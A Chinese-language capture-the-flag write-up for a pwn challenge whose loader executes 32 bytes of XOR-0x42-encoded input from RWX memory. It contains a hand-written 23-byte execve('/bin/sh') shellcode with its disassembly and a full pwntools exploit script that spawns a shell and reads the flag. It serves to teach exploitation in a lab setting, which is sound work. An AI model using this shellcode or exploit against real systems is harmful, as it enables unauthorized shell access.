# plugin 题解

这题跟栈溢出没关系，别看到 NX 就条件反射想 ROP。

![checksec](images/01-checksec.png)

*图 1*

跑起来是这样：

```
插件加载器 v1.0
github.com/laozhang/plugin-loader
"Absolutely safe. Trust me."

请粘贴插件（已编码，max 32 bytes）：
```

随便发几个字节（比如 `nop; ret`），它回你：

```
已解码 3 字节，正在执行...
执行完毕。
```

一句话：它把你发的东西解码之后直接执行。注意是「已解码」——输入要先编码。

Ghidra 里 `main` 就三件事：

![mmap](images/02-mmap.png)

*图 2：prot = 0x7，read 上限 0x20，最后 call rax*

`mmap` 的 `prot = 0x7`，读、写、执行都给；`read` 最多读 `0x20 = 32` 字节；最后 `call *%rax` 跳到那块内存。

![main](images/03-main-ghidra.png)

*图 3：Ghidra 里 main（`FUN_004011b9`），mmap → read → xor 0x42 → `(*__buf)()`*

所以它不是“有漏洞”，是本来就打算执行你的字节。NX 保护的是栈和堆，`mmap(PROT_EXEC)` 申请的内存不受影响。

限制有两个。一是输入要编码：`read` 之后程序对每个字节做了一次 `xor 0x42`：

```
pwndbg> x/4i 0x401292
   0x401292:	mov    rax,QWORD PTR [rbp-0x10]
   0x401299:	xor    edx,0x42
   0x40129c:	mov    BYTE PTR [rax],dl
   0x40129e:	add    DWORD PTR [rbp-0x4],0x1
```

发原始 shellcode 进去，执行的是异或过的乱码，所以要先 `xor(sc, 0x42)`，长度不变。二是最多 32 字节：`shellcraft.sh()` 在 amd64 上是 48 字节，发过去只会进去前 32 字节，后面被截断，跑到一半就 SIGSEGV。

![truncated](images/04-truncated.png)

*图 4：48 字节的 shellcraft 被截断*

于是手写一段最短的 `execve("/bin/sh", NULL, NULL)`：

```python
shellcode = (
    b"\x48\x31\xf6"                              # xor rsi, rsi
    b"\x56"                                      # push rsi
    b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68"  # mov rdi, "//bin/sh"
    b"\x57"                                      # push rdi
    b"\x54"                                      # push rsp
    b"\x5f"                                      # pop rdi
    b"\x6a\x3b"                                  # push 0x3b
    b"\x58"                                      # pop rax
    b"\x99"                                      # cdq
    b"\x0f\x05"                                  # syscall
)
```

反汇编：

```asm
0:  48 31 f6                xor    rsi, rsi
3:  56                      push   rsi
4:  48 bf 2f 62 69 6e 2f 2f 73 68   movabs rdi, 0x68732f2f6e69622f
e:  57                      push   rdi
f:  54                      push   rsp
10: 5f                      pop    rdi
11: 6a 3b                   push   0x3b
13: 58                      pop    rax
14: 99                      cdq
15: 0f 05                   syscall
```

`xor rsi, rsi` 把 argv 清成 NULL；`push rsi` 补上字符串结尾的 0；`movabs rdi` 把 `//bin/sh` 写进寄存器；`push rdi` / `push rsp` / `pop rdi` 让 rdi 指向栈上的字符串；`push 0x3b` / `pop rax` 把调用号设成 59；`cdq` 把 rdx 清 0；最后 `syscall`。`push rsp; pop rdi` 就是 `mov rdi, rsp`，但少一个字节——23 和 24 的区别就在这。

exp 就是把这 23 字节异或 0x42 发过去：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./plugin')

# 23 字节 execve("/bin/sh", NULL, NULL)
sc = (
    b'\x48\x31\xf6'                              # xor rsi, rsi
    b'\x56'                                      # push rsi
    b'\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68'  # mov rdi, '//bin/sh'
    b'\x57\x54\x5f'                              # push rdi; push rsp; pop rdi
    b'\x6a\x3b\x58'                              # push 0x3b; pop rax
    b'\x99'                                      # cdq
    b'\x0f\x05'                                  # syscall
)

p.recvuntil('请粘贴插件（已编码，max 32 bytes）：'.encode())
p.sendline(xor(sc, 0x42))          # 程序会先异或 0x42 再执行
p.recvuntil('正在执行...'.encode())
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

跑一下：

```
$ python3 solve.py
[*] Starting local process './plugin'
...
flag{local_test_flag}
```

![getshell](images/05-getshell.png)

*图 5：23 字节版本跑通*

拿到 shell 之后 `cat /flag` 就行，用不着 ROP。
